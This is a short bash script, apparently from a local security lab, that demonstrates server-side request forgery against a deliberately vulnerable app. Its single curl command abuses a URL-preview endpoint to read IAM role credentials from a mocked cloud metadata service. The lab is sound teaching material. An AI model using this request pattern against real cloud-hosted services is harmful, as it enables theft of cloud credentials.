#!/usr/bin/env bash
echo "=== SSRF to Cloud Metadata ==="
echo ""
echo "Start servers first:"
echo "  Terminal 1: cd vulnerable-app && dotnet run"
echo "  Terminal 2: cd metadata-mock && dotnet run"
echo ""
echo "--- Exploit: fetch mock metadata via SSRF ---"
curl -s "http://localhost:5000/api/preview?url=http://localhost:8888/latest/meta-data/iam/security-credentials/my-role" | jq .
